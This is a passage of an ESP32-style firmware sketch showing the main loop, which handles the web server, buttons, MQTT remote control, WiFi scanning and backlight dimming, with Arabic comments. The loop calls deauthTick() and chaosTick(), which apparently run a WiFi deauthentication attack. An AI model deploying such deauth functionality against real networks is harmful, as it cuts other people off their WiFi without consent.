  setupRoutes(); server.begin();

  // MQTT setup
  mqtt.setServer(MQTT_HOST, MQTT_PORT);
  mqtt.setCallback(mqttCallback);
  mqtt.setKeepAlive(30);
  mqtt.setBufferSize(512);
  if(WiFi.status()==WL_CONNECTED && !apMode){
    mqttReconnect();
  }
}

// ─── Loop ─────────────────────────────────────────────────────
uint32_t lastFrame=0, lastWifiCheck=0, lastScanCollect=0, lastConsolePingT=0;

void loop(){
  if(apMode) dns.processNextRequest();
  server.handleClient();
  pollBoth();
  pollBtn(bL,true);
  pollBtn(bR,false);

  uint32_t now=millis();

  if(moodUntil&&now>moodUntil){ mood=M_NORMAL; moodUntil=0; }

  if(!apMode&&now-lastWifiCheck>12000){
    lastWifiCheck=now;
    if(WiFi.status()!=WL_CONNECTED) WiFi.reconnect();
  }

  // ─── إدارة الطاقة: تخفيف الإضاءة تلقائياً ───────────────────
  uint32_t idle=now-lastActivity;
  if(idle>SLEEP_AFTER&&!isDimmed){
    // وضع النوم: إضاءة صفر
    analogWrite(PIN_BL,0); isDimmed=true;
  } else if(idle>DIM_AFTER&&!isDimmed){
    // تخفيف الإضاءة بعد دقيقة
    analogWrite(PIN_BL,BL_DIM); isDimmed=true;
  } else if(idle<=DIM_AFTER&&isDimmed){
    // إضاءة كاملة عند العودة
    analogWrite(PIN_BL,BL_BRIGHT); isDimmed=false;
  } else if(aiBusy&&isDimmed){
    // AI شغّال → أضئ الشاشة
    analogWrite(PIN_BL,BL_BRIGHT); isDimmed=false;
  }

  if(chaosMode) chaosTick();
  if(deauthRunning) deauthTick();

  // MQTT loop (التواصل البعيد)
  mqttLoop();

  // جمع WiFi scan results
  if(now-lastScanCollect>1000){ lastScanCollect=now; collectWifiScan(); }

  // SSE loop — بث الحالة للمتصلين
  sseLoop();

  // ping CONSOLE كل 30 ثانية
  if(cfgConsoleIP.length()&&now-lastConsolePingT>30000){
    lastConsolePingT=now;
    pingConsole();
  }

  if(now-lastFrame>=33){ lastFrame=now; render(); }
}
